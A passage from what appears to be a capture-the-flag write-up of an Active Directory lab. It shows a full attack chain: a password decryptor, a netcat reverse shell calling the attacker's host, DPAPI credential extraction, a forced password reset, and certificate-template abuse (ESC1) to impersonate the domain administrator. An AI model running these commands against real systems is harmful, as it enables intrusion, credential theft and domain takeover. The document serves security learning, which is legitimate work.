# keymap1 is used when the magic key string is "@7d5fd09%a842^e83e!dc9f6"
# keymap2 is used when the magic key string is "a3oij89FF!apoife"
KEYMAP1 = {
    "key": bytes([125, 113, 232, 233, 160, 34, 123, 208]),
    "iv":  bytes([224, 222, 8, 14, 29, 138, 139, 223]),
}

KEYMAP2 = {
    "key": bytes([180, 63, 132, 209, 16, 180, 233, 145]),
    "iv":  bytes([1, 216, 174, 230, 73, 173, 146, 39]),
}


def decrypt(ciphertext_b64: str, keymap: dict) -> str:
    """DES-CBC decrypt a base64 ciphertext with the given key/iv pair."""
    raw = b64decode(ciphertext_b64)
    cipher = DES.new(keymap["key"], DES.MODE_CBC, keymap["iv"])
    plain = cipher.decrypt(raw)
    plain = unpad(plain, DES.block_size)       # PKCS7
    return plain.decode("utf-8")


def try_both(ciphertext_b64: str):                                                                                                                                                    
    """Try both keymaps, print whichever one produces readable output."""                                                                                                             
    for name, km in [("keymap1", KEYMAP1), ("keymap2", KEYMAP2)]:                                                                                                                     
        try:                                                                                                                                                                          
            pw = decrypt(ciphertext_b64, km)                                                                                                                                          
            print(f"[+] {name}: {pw}")                                                                                                                                                
        except Exception as e:                                                                                                                                                        
            print(f"[-] {name}: {e.__class__.__name__}: {e}")


if __name__ == "__main__":
    import sys
    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <base64_password_encrypted>")
        sys.exit(1)
    try_both(sys.argv[1])
```

we retreived credential from on the key
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ python3 sm_decrypt.py 66e7ppLOBF7UdzDv7zK6MJ1rmyUb1Cby
[-] keymap1: ValueError: Padding is incorrect.
[+] keymap2: RiverDragon#Storm25
```

we can verify using ldap
```bash
┌──(penguin㉿0X0F)-[~/OSCP]
└─$ nxc ldap 10.129.219.150 -u noah.b -p 'RiverDragon#Storm25'
LDAP        10.129.219.150  389    DC               [*] Windows 11 / Server 2025 Build 26100 (name:DC) (domain:danglingtree.htb) (signing:Enforced) (channel binding:Never) 
LDAP        10.129.219.150  389    DC               [+] danglingtree.htb\noah.b:RiverDragon#Storm25 
```

we can use Runasc.exe to test the user authentication from the svc_mail shell
```Powershell
PS C:\Users\Public> .\RunasCs.exe noah.b 'RiverDragon#Storm25' "cmd /c whoami /all"
[*] Warning: The logon for user 'noah.b' is limited. Use the flag combination --bypass-uac and --logon-type '8' to obtain a more privileged token.


USER INFORMATION
----------------

User Name           SID                                         
=================== ============================================
danglingtree\noah.b S-1-5-21-4220238332-57023728-1129110646-1602


GROUP INFORMATION
-----------------

Group Name                                 Type             SID          Attributes                                        
========================================== ================ ============ ==================================================
Everyone                                   Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
BUILTIN\Certificate Service DCOM Access    Alias            S-1-5-32-574 Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access Alias            S-1-5-32-554 Group used for deny only                          
NT AUTHORITY\INTERACTIVE                   Well-known group S-1-5-4      Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                              Well-known group S-1-2-1      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication           Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level     Label            S-1-16-8192                                                    


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State   
============================= ============================== ========
SeMachineAccountPrivilege     Add workstations to domain     Disabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled


USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
```

### Shell as Noah
i used nc.exe to get the reverse shell by transferring with an python server
`Termianl -1`
```Powershell
PS C:\Users\Public> .\RunasCs.exe noah.b 'RiverDragon#Storm25' "cmd /c C:\Users\Public\nc.exe 10.10.16.234  4446 -e cmd"
```
we can start our listner to catch the shell
`Terminal -2`
```bash

┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ rlwrap nc -lvnp 4446
listening on [any] 4446 ...
connect to [10.10.16.234] from (UNKNOWN) [10.129.219.150] 65002
Microsoft Windows [Version 10.0.26100.33158]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\System32>whoami
whoami
danglingtree\noah.b

C:\Windows\System32>
```

Now we got the first flag : ) after a long chain
```bash
PS C:\Users\noah.b\Desktop> cat user.txt
cat user.txt
c5ab716c4c23dd16bbe23b24dadeda87
PS C:\Users\noah.b\Desktop> 
```
Noah doesnt seems to have any other privelege or ACLs we can abuse ![Dangling Tree screenshot 18](../../assets/images/dangling-tree-18.png)

he has same ACL as `svc_mail` we can start looking for more host-based enumeration

we can start looking for DPAPI Blobs we can automate this with sharpdpapi
```bash
S C:\USERS\pUBLIC> .\SharpDPAPI.exe triage
.\SharpDPAPI.exe triage

  __                 _   _       _ ___ 
 (_  |_   _. ._ ._  | \ |_) /\  |_) |  
 __) | | (_| |  |_) |_/ |  /--\ |  _|_ 
                |                      
  v1.11.2                               


[*] Action: User DPAPI Credential and Vault Triage

[*] Triaging Credentials for current user


Folder       : C:\Users\noah.b\AppData\Roaming\Microsoft\Credentials\

  CredFile           : 57FFB67D684C67F09E7153B9C7CC3940

    guidMasterKey    : {f53fcaba-f057-48e8-8f92-0180d274bf0f}
    size             : 490
    flags            : 0x20000000 (CRYPTPROTECT_SYSTEM)
    algHash/algCrypt : 32782 (CALG_SHA_512) / 26128 (CALG_AES_256)
    description      : Enterprise Credential Data

    [X] MasterKey GUID not in cache: {f53fcaba-f057-48e8-8f92-0180d274bf0f}


[*] Triaging Vaults for the current user


[*] Triaging Vault folder: C:\Users\noah.b\AppData\Local\Microsoft\Vault\4BF4C442-9B8A-41A0-B380-DD4A704DDB28

  VaultID            : 4bf4c442-9b8a-41a0-b380-dd4a704ddb28
  Name               : Web Credentials
    guidMasterKey    : {f53fcaba-f057-48e8-8f92-0180d274bf0f}
    size             : 324
    flags            : 0x20000000 (CRYPTPROTECT_SYSTEM)
    algHash/algCrypt : 32782 (CALG_SHA_512) / 26128 (CALG_AES_256)
    description      : 
    [X] MasterKey GUID not in cache: {f53fcaba-f057-48e8-8f92-0180d274bf0f}


[*] Triaging RDCMan Settings Files for current user

[*] Triaging KeePass ProtectedUserKey.bin files for current user


Folder       : C:\Users\noah.b\AppData\Roaming\Microsoft\Crypto\Keys\

    [!] de7cf8a7901d2ad13e5c67c29e5d1662_7e3eed90-c5c8-454a-b770-3a10451f3b2d masterkey needed: {f53fcaba-f057-48e8-8f92-0180d274bf0f}

```

but i prefer using impacket-dpapi to extract the credential because much more confident got used to it but i always use this tool triage

converting the masterkey to the base64 
```Powershell
PS C:\Users\noah.b\AppData\Roaming\Microsoft\Protect\S-1-5-21-4220238332-57023728-1129110646-1602> [Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\Users\noah.b\AppData\Roaming\Microsoft\Protect\S-1-5-21-4220238332-57023728-1129110646-1602\f53fcaba-f057-48e8-8f92-0180d274bf0f'))
[Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\Users\noah.b\AppData\Roaming\Microsoft\Protect\S-1-5-21-4220238332-57023728-1129110646-1602\f53fcaba-f057-48e8-8f92-0180d274bf0f'))
AgAAAAAAAAAAAAAAZgA1ADMAZgBjAGEAYgBhAC0AZgAwADUANwAtADQAOABlADgALQA4AGYAOQAyAC0AMAAxADgAMABkADIANwA0AGIAZgAwAGYAAAAAAAAAAAAAAAAAsAAAAAAAAACQAAAAAAAAAAAAAAAAAAAArAEAAAAAAAACAAAAsKvDzOBXv2B3GF9RxHE4k0AfAAAOgAAAEGYAAN5KleKX2+H3tx087uB0kfMP24R+PSk+wRYTRjfy97uP1zhKYaeYOyeB8BY2AwXjQI0BC4uppIF+JjcNcuOyyYARjnsctpw9XP6/4/c7LpDteV8m7yUbskzlFR/3kbrM33qthBDFZeUEfaNQhY5rAZj9OwIaOuQi0ZuY4yUI4xlJlKqp+2eBz6eNTY1elp5LtwIAAAAe2rRvsQN5daBkvhcim4I9QB8AAA6AAAAQZgAApVlvGJalvtxaNI34D0MQdoYlRa1ABk853Q+TcOTu5UbmSpd9XZyDhjba8OyUuURr+J18+aqxeFajR+mkVjQkv2hFwq/w6e7gGlixyW13X23vLkiSMK+ChUNdkpm4FdfSHt3XEDERdamPn0NlAih9xwMAAAAAAQAAkAAAAFgT1Sp+DeVFsm3VdwIIEg/7JQbMXScHscECKxLnIIdrlz7ajBoSJuOQ/giw9775H7C6UDdlJd/HtKeFCNgmB7MWEbIr27NAZ1d1sMCD8UnTMl9/7i4+cz1g3Iy5DorfWlmGMrKAwTM6ZDuNi0uR7byB7bqYHRtyKam7W26tKPFjKvV2sYSN+wFqUqSXI4AIFrre6BklJyg59HsLk+TBceCvtPbsL++YRdLZ6d7MJJdcmReF/RIHzNvn/QiE9tM7X8mrbBso/w1WV/L3aN/tuEs745R6TL/of9wUpUaQEOiJd+xV3lq2G3XsR9MTtFWgvGL6B3Ag2puJ1JECPStoxO/m6R62X9KjuOrcj1i/xSIYNGvmn3ETFl9ucWjcKNp58eoQp/rkr66qEttPBAZdc1MiGf7dwSeYszwZOYS1dATMnFV0cVdWayu6pf2dar7qxVKMea32U7aBimilbNGB/4SLy5nkxdw7fCE1fxCJbEwSr8qMc1B5M7Wlo9PNHbHTcOUumFBm6p7e3aSiyrJwbUChvLUlPllPVkcZ8kkytiya
```

then we can save the base64 masterkey to our host machine and convert it .bin file to extract the credential blob
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ cat Master_key | base64 -d > masterkey.bin
```

now we can do the same for the credential blob as well
```Powershell
PS C:\Users\noah.b\AppData\Roaming\Microsoft\Credentials> [Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\Users\noah.b\AppData\Roaming\Microsoft\Credentials\57FFB67D684C67F09E7153B9C7CC3940'))
[Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\Users\noah.b\AppData\Roaming\Microsoft\Credentials\57FFB67D684C67F09E7153B9C7CC3940'))
AQAAAN4BAAAAAAAAAQAAANCMnd8BFdERjHoAwE/Cl+sBAAAAuso/9Vfw6EiPkgGA0nS/DwAAACA6AAAARQBuAHQAZQByAHAAcgBpAHMAZQAgAEMAcgBlAGQAZQBuAHQAaQBhAGwAIABEAGEAdABhAA0ACgAAABBmAAAAAQAAIAAAAGIMkbwl3TplTwXTnSiEPIRv+zEMpHI2v4/WehFd5kPFAAAAAA6AAAAAAgAAIAAAADwBBF1dk/VjuTxZM6t1PgvUo70sm5K1MJWmmezmJ/ux0AAAAHiiFx1O/yz7J9NfO7S69GyHol5zmT+1xPxEXhEgOYZd1xGaLLOsRU4uTkWquK86YG+nSoCvhvoehFX2QEjYZKkpuiLXDUzmIV/taUo6zkM5MQ97+4yKPlv31NGkCRvPmD41KBCqkqczx4o15/J66sU7MproL8+Fzuxhhga+aYWwXLtCuNfzLoT5gS5R0egDw4f6jzmhmyt4nYchoCpBUxFMmRZEU7IuSlhIm9+QGuoWUZEfvoZwA5x6TScbzXptcj0JYPeIIjOMICB9CWetmElAAAAAI8bE6h5fKJAm1bdSMjruIR3IwK605bAdWflUQhH6+rm/bPHp+fw5pGX9NX7NKQSB/MO0SEHzUVhHc2FBZNLSoA==
```
then decode it and save it our host machine

```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ cat credential_blob | base64 -d > cred.bin
```

Now we can decrypt the master key  with the user sid and passowrd
![Dangling Tree screenshot 19](../../assets/images/dangling-tree-19.png)
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ impacket-dpapi masterkey -file masterkey.bin -sid S-1-5-21-4220238332-57023728-1129110646-1602 -password 'RiverDragon#Storm25'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[MASTERKEYFILE]
Version     :        2 (2)
Guid        : f53fcaba-f057-48e8-8f92-0180d274bf0f
Flags       :        0 (0)
Policy      :        0 (0)
MasterKeyLen: 000000b0 (176)
BackupKeyLen: 00000090 (144)
CredHistLen : 00000000 (0)
DomainKeyLen: 000001ac (428)

Decrypted key with User Key (MD4 protected)
Decrypted key: 0x7120d9adb3b8ccd8901bf9e2a29afabcbbcbdb5a13a24a1817bda49097c7ff3c8e5d71f34ae43850a136dc64dbd37061d4f9c34bdbdca21aa8af57d26baad0d8
```

Using the decryption key we can extract the credential from the credential_blob we saved earlier
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ impacket-dpapi credential -file cred.bin -key 0x7120d9adb3b8ccd8901bf9e2a29afabcbbcbdb5a13a24a1817bda49097c7ff3c8e5d71f34ae43850a136dc64dbd37061d4f9c34bdbdca21aa8af57d26baad0d8
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[CREDENTIAL]
LastWritten : 2026-03-27 22:03:38+00:00
Flags       : 0x00000030 (CRED_FLAGS_REQUIRE_CONFIRMATION|CRED_FLAGS_WILDCARD_MATCH)
Persist     : 0x00000003 (CRED_PERSIST_ENTERPRISE)
Type        : 0x00000002 (CRED_TYPE_DOMAIN_PASSWORD)
Target      : Domain:target=PC01.danglingtree.htb
Description : 
Unknown     : 
Username    : alex.o
Unknown     : SunsetMountainPeak@2025
```

we found the new credential `alex.o - SunsetMountainPeak@2025`
![Dangling Tree screenshot 20](../../assets/images/dangling-tree-20.png)

Alex have the force change password ACL on jake , we can abuse that to set an arbitrary password we like
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ bloodyAD --host 10.129.219.150 -d danglingtree.htb -u 'alex.o' -p 'SunsetMountainPeak@2025' set password 'JAKE.H' 'Password@123'
[+] Password changed successfully!
```

we can verify this with nxc  on ldap protocol
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ nxc ldap 10.129.219.150 -u JAKE.H  -p 'Password@123'
LDAP        10.129.219.150  389    DC               [*] Windows 11 / Server 2025 Build 26100 (name:DC) (domain:danglingtree.htb) (signing:Enforced) (channel binding:Never) 
LDAP        10.129.219.150  389    DC               [+] danglingtree.htb\JAKE.H:Password@123 
```

we can look for any vulnerable templates in the cert to abuse , with certipy-ad
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ certipy-ad find -u JAKE.H@danglingtree.htb -p 'Password@123' -dc-ip 10.129.219.150 -vulnerable -stdout
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 16 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'danglingtree-DC-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'danglingtree-DC-CA'
[*] Checking web enrollment for CA 'danglingtree-DC-CA' @ 'dc.danglingtree.htb'
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : danglingtree-DC-CA
    DNS Name                            : dc.danglingtree.htb
    Certificate Subject                 : CN=danglingtree-DC-CA, DC=danglingtree, DC=htb
    Certificate Serial Number           : 6E77D503246E55B34D28C464F186BD4B
    Certificate Validity Start          : 2026-08-03 16:32:49+00:00
    Certificate Validity End            : 2126-08-03 16:42:49+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : DANGLINGTREE.HTB\Administrators
      Access Rights
        Enroll                          : DANGLINGTREE.HTB\Authenticated Users
        ManageCertificates              : DANGLINGTREE.HTB\Helpdesk_Cert_Support
                                          DANGLINGTREE.HTB\Domain Admins
                                          DANGLINGTREE.HTB\Enterprise Admins
                                          DANGLINGTREE.HTB\Administrators
        ManageCa                        : DANGLINGTREE.HTB\Domain Admins
                                          DANGLINGTREE.HTB\Enterprise Admins
                                          DANGLINGTREE.HTB\Administrators
    [+] User Enrollable Principals      : DANGLINGTREE.HTB\Authenticated Users
    [+] User ACL Principals             : DANGLINGTREE.HTB\Helpdesk_Cert_Support
    [!] Vulnerabilities
      ESC7                              : User has dangerous permissions.
Certificate Templates                   : [!] Could not find any certificate templates
```
from what i understood in ESC7 misconfiguration they have excess access controls on certificate authority if the user have has privileged roles on a certificate authority, they can potentially elevate their privileges in the domain
>https://docs.specterops.io/ghostpack-docs/Certify.wik-mdx/esc7-vulnerable-certificate-authority-access-control

however we also need at least one template with `Requires Manager Approval = True` that low-priv users can enroll in. This box has no such template, making ESC7 a false-positive.

Now we authenticated as JAKE.H on `RDP`

```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ xfreerdp3 /u:JAKE.H /p:'Password@123' /v:10.129.219.150 /dynamic-resolution /cert:ignore
```
![Dangling Tree screenshot 21](../../assets/images/dangling-tree-21.png)

we can verify the dacl privelege using dacledit tool
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ impacket-dacledit -action read -principal Template_Editors -target-dn 'CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=danglingtree,DC=htb' 'danglingtree.htb/JAKE.H:Password@123' -dc-ip 10.129.220.117  -use-ldaps
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Parsing DACL
[*] Printing parsed DACL
[*] Filtering results for SID (S-1-5-21-4220238332-57023728-1129110646-1107)
[*]   ACE[0] info                
[*]     ACE Type                  : ACCESS_ALLOWED_ACE
[*]     ACE flags                 : None
[*]     Access mask               : ReadControl, ReadProperties, ListChildObjects, CreateChild (0x20015)
[*]     Trustee (SID)             : Template_Editors (S-1-5-21-4220238332-57023728-1129110646-1107)
```
This attack is CREATE_CHILD on `CN=Certificate Templates` --> ESC1. It's not in the classic ESC1-16 taxonomy (Certipy's `-vulnerable` won't flag it). It's a container-level ACL abuse that leverages the end-state of ESC1 (template-level `ENROLLEE_SUPPLIES_SUBJECT`).

we can look for any dangling templates , we can use ldeep to fully enumerate the templates
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ ldeep ldap -u JAKE.H -p 'Password@123' -d danglingtree.htb -s ldaps://10.129.220.117 pkis
Certificate Authorities
1
CA Name                       : danglingtree-DC-CA
DNS Name                      : dc.danglingtree.htb
Certificate Subject           : CN=danglingtree-DC-CA, DC=danglingtree, DC=htb
Associated Templates          
                                RemoteAccessVPN
                                EmployeeAuthTemplate
                                VPNUserTemplate
                                DirectoryEmailReplication
                                DomainControllerAuthentication
                                KerberosAuthentication
                                EFSRecovery
                                EFS
                                DomainController
                                WebServer
                                Machine
                                User
                                SubCA
                                Administrator
```

then we can cross-compare with certipy templates .
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ certipy-ad find -u JAKE.H@danglingtree.htb -p 'Password@123' -dc-ip 10.129.220.117 -stdout -enabled | grep "Template Name"
Certipy v5.0.4 - by Oliver Lyak (ly4k)
    Template Name                       : KerberosAuthentication
    Template Name                       : DirectoryEmailReplication
    Template Name                       : DomainControllerAuthentication
    Template Name                       : SubCA
    Template Name                       : WebServer
    Template Name                       : DomainController
    Template Name                       : Machine
    Template Name                       : EFSRecovery
    Template Name                       : Administrator
    Template Name                       : EFS
    Template Name                       : User
```

which give us  the three orphaned template`EmployeeAuthTemplate, RemoteAccessVPN, VPNUserTemplate`

> I was wondering if i could enumerate this faster without manually checking one by one if their was an module on certipy it would have been much better : )  ,

claude helped me to build an small script to automate this ! which we can use to find the dangling template much faster 
```bash
#!/usr/bin/env python3
"""
find_dangling_templates.py — Enumerate dangling certificate template references.
Compares each CA's certificateTemplates attribute against actual pKICertificateTemplate 
objects in the forest's Certificate Templates container. Any name a CA publishes but 
without a backing object = dangling = exploitable with CREATE_CHILD on the container.
"""
import ssl, argparse
from ldap3 import Server, Connection, Tls, NTLM, ALL, BASE, LEVEL

p = argparse.ArgumentParser()
p.add_argument("-d", "--domain", required=True, help="Domain FQDN (e.g. danglingtree.htb)")
p.add_argument("-u", "--username", required=True)
p.add_argument("-p", "--password", required=True)
p.add_argument("--dc-ip", required=True, help="DC IP")
args = p.parse_args()

base_dn = ",".join([f"DC={d}" for d in args.domain.split(".")])
config_dn = f"CN=Configuration,{base_dn}"
templates_dn = f"CN=Certificate Templates,CN=Public Key Services,CN=Services,{config_dn}"
enrollment_dn = f"CN=Enrollment Services,CN=Public Key Services,CN=Services,{config_dn}"

tls = Tls(validate=ssl.CERT_NONE)
s = Server(args.dc_ip, port=636, use_ssl=True, tls=tls, get_info=ALL)
c = Connection(s, user=f"{args.domain}\\{args.username}", password=args.password,
               authentication=NTLM, auto_bind=True)

# All CAs under Enrollment Services
c.search(enrollment_dn, "(objectClass=pKIEnrollmentService)", LEVEL,
         attributes=["cn", "certificateTemplates"])
cas = {e.cn.value: set(e.certificateTemplates.values) for e in c.entries}

# Actual template objects
c.search(templates_dn, "(objectClass=pKICertificateTemplate)", LEVEL, attributes=["cn"])
existing = {e.cn.value for e in c.entries}

print(f"[*] Found {len(existing)} template objects in AD")
for ca_name, pub_list in cas.items():
    dangling = pub_list - existing
    print(f"\n[*] CA: {ca_name}")
    print(f"    Published: {len(pub_list)}  |  Dangling: {len(dangling)}")
    for d in sorted(dangling):
        print(f"    [!] DANGLING: {d}")

if not any(cas[c] - existing for c in cas):
    print("\n[+] No dangling templates found.")
```

> NOTE:- at the time of testing already pawned this lab, so ignore the number of template here but it work perfectly fine

```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ python3 dangling_Template.py -d danglingtree.htb -u JAKE.H -p 'Password@123' --dc-ip 10.129.220.117
[*] Found 36 template objects in AD

[*] CA: danglingtree-DC-CA
    Published: 14  |  Dangling: 1
    [!] DANGLING: VPNUserTemplate
```

we can open powershell in our rdp and we can create child template , The template name must match one of the dangling references in the CA's publish list. We can't pick an arbitrary name (like `pwned`) because JAKE.H lacks write access to the CA's `certificateTemplates` attribute
```Powershell
PS C:\Users\JAKE.H> $container = "LDAP://CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=danglingtree,DC=htb"
PS C:\Users\JAKE.H> $parent = [ADSI]$container
PS C:\Users\JAKE.H> $new = $parent.Create("pKICertificateTemplate", "CN=EmployeeAuthTemplate")
PS C:\Users\JAKE.H> $new.Put("displayName", "EmployeeAuthTemplate")
PS C:\Users\JAKE.H> $new.Put("flags", 131680)
PS C:\Users\JAKE.H> $new.Put("revision", 100)
PS C:\Users\JAKE.H> $new.Put("pKIDefaultKeySpec", 1)
PS C:\Users\JAKE.H> $new.Put("pKIMaxIssuingDepth", 0)
PS C:\Users\JAKE.H> $new.Put("msPKI-Template-Schema-Version", 2)
PS C:\Users\JAKE.H> $new.Put("msPKI-Template-Minor-Revision", 1)
PS C:\Users\JAKE.H> $new.Put("msPKI-RA-Signature", 0)
PS C:\Users\JAKE.H> $new.Put("msPKI-Minimal-Key-Size", 2048)
PS C:\Users\JAKE.H> $new.SetInfo()
PS C:\Users\JAKE.H> Write-Host "[+] Template created" -ForegroundColor Green
[+] Template created
```

then we can verify
```powershell

([ADSI]"LDAP://CN=EmployeeAuthTemplate,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=danglingtree,DC=htb").distinguishedName
```
Now we need to edit the DACL to FullControl ACE
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ impacket-dacledit -action write -rights FullControl -principal JAKE.H -target-dn 'CN=EmployeeAuthTemplate,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=danglingtree,DC=htb' 'danglingtree.htb/JAKE.H:Password@123' -dc-ip 10.129.220.117 -use-ldaps
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

/usr/share/doc/python3-impacket/examples/dacledit.py:390: DeprecationWarning: codecs.open() is deprecated. Use open() instead.
  with codecs.open(self.filename, 'w', 'utf-8') as outfile:
[*] DACL backed up to dacledit-20261128-022105.bak
[*] DACL modified successfully!
```
we can use certipy-ad to edit the template vulernable to ESC1 
```bash
certipy-ad template -u JAKE.H@danglingtree.htb -p 'Password@123' -dc-ip 10.129.220.117 -template 'EmployeeAuthTemplate' -write-default-configuration
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Saving current configuration to 'EmployeeAuthTemplate.json'
[*] Wrote current configuration for 'EmployeeAuthTemplate' to 'EmployeeAuthTemplate.json'
[*] Updating certificate template 'EmployeeAuthTemplate'
[*] Adding:
[*]     pKIKeyUsage: b'\x86\x00'
[*]     pKICriticalExtensions: ['2.5.29.19', '2.5.29.15']
[*]     pKIExpirationPeriod: b'\x00@9\x87.\xe1\xfe\xff'
[*]     pKIOverlapPeriod: b'\x00\x80\xa6\n\xff\xde\xff\xff'
[*]     pKIExtendedKeyUsage: ['1.3.6.1.5.5.7.3.2']
[*]     msPKI-Certificate-Application-Policy: ['1.3.6.1.5.5.7.3.2']
[*]     pKIDefaultCSPs: ['2,Microsoft Base Cryptographic Provider v1.0', '1,Microsoft Enhanced Cryptographic Provider v1.0']
[*]     msPKI-Enrollment-Flag: 0
[*]     msPKI-Private-Key-Flag: 16
[*]     msPKI-Certificate-Name-Flag: 1
[*] Replacing:
[*]     nTSecurityDescriptor: b'\x01\x00\x04\x9c0\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x14\x00\x00\x00\x02\x00\x1c\x00\x01\x00\x00\x00\x00\x00\x14\x00\xff\x01\x0f\x00\x01\x01\x00\x00\x00\x00\x00\x05\x0b\x00\x00\x00\x01\x01\x00\x00\x00\x00\x00\x05\x0b\x00\x00\x00'
[*]     flags: 66104
[*]     pKIDefaultKeySpec: 2
[*]     pKIMaxIssuingDepth: -1
Are you sure you want to apply these changes to 'EmployeeAuthTemplate'? (y/N): y
[*] Successfully updated 'EmployeeAuthTemplate'
```

requesting the admin cert but seems like it failed to request an certificate
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ certipy-ad req -u 'JAKE.H@danglingtree.htb' -p 'Password@123' -dc-ip 10.129.220.117 -target '10.129.220.117' -ca 'danglingtree-DC-CA' -template 'EmployeeAuthTemplate' -upn 'administrator@danglingtree.htb' -sid 'S-1-5-21-4220238332-57023728-1129110646-500' -debug
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[+] DC host (-dc-host) not specified. Using domain as DC host
[+] Nameserver: '10.129.220.117'
[+] DC IP: '10.129.220.117'
[+] DC Host: 'DANGLINGTREE.HTB'
[+] Target IP: '10.129.220.117'
[+] Remote Name: '10.129.220.117'
[+] Domain: 'DANGLINGTREE.HTB'
[+] Username: 'JAKE.H'
[+] Generating RSA key
[*] Requesting certificate via RPC
[+] Trying to connect to endpoint: ncacn_np:10.129.220.117[\pipe\cert]
[+] Connected to endpoint: ncacn_np:10.129.220.117[\pipe\cert]
[*] Request ID is 18
[-] Got error while requesting certificate: code: 0x80094800 - CERTSRV_E_UNSUPPORTED_CERT_TYPE - The requested certificate template is not supported by this CA.
Would you like to save the private key? (y/N): y
[*] Saving private key to '18.key'
[+] Attempting to write data to '18.key'
[+] Data written to '18.key'
[*] Wrote private key to '18.key'
[-] Failed to request certificate
```
The CA uses `msPKI-Cert-Template-OID` to uniquely identify a template. Without it, the CA receives our request, finds the template object by name, but can't match it to an issuance policy
```Powershell
PS C:\Users\JAKE.H> $t = [ADSI]"LDAP://CN=EmployeeAuthTemplate,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=danglingtree,DC=htb"
PS C:\Users\JAKE.H> $t.Put("msPKI-Cert-Template-OID", "1.3.6.1.4.1.311.21.8.13218431.14779392.10764427.12370424.10671376.174.1337.1338")  # different suffix
PS C:\Users\JAKE.H> $t.SetInfo()
PS C:\Users\JAKE.H> $t.psbase.RefreshCache()
PS C:\Users\JAKE.H> $t.'msPKI-Cert-Template-OID'
1.3.6.1.4.1.311.21.8.13218431.14779392.10764427.12370424.10671376.174.1337.1338
PS C:\Users\JAKE.H>
```
then we can request and certification to impersonate the adminisrtator by abusing `ESC1`
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ certipy-ad req -u 'JAKE.H@danglingtree.htb' -p 'Password@123' -dc-ip 10.129.220.117 -target '10.129.220.117' -ca 'danglingtree-DC-CA' -template 'EmployeeAuthTemplate' -upn 'administrator@danglingtree.htb' -sid 'S-1-5-21-4220238332-57023728-1129110646-500'
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 27
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@danglingtree.htb'
[*] Certificate object SID is 'S-1-5-21-4220238332-57023728-1129110646-500'
[*] Saving certificate and private key to 'administrator.pfx'
File 'administrator.pfx' already exists. Overwrite? (y/n - saying no will save with a unique filename): y
[*] Wrote certificate and private key to 'administrator.pfx'
```
then we can PKINIT authentication
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.220.117
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@danglingtree.htb'
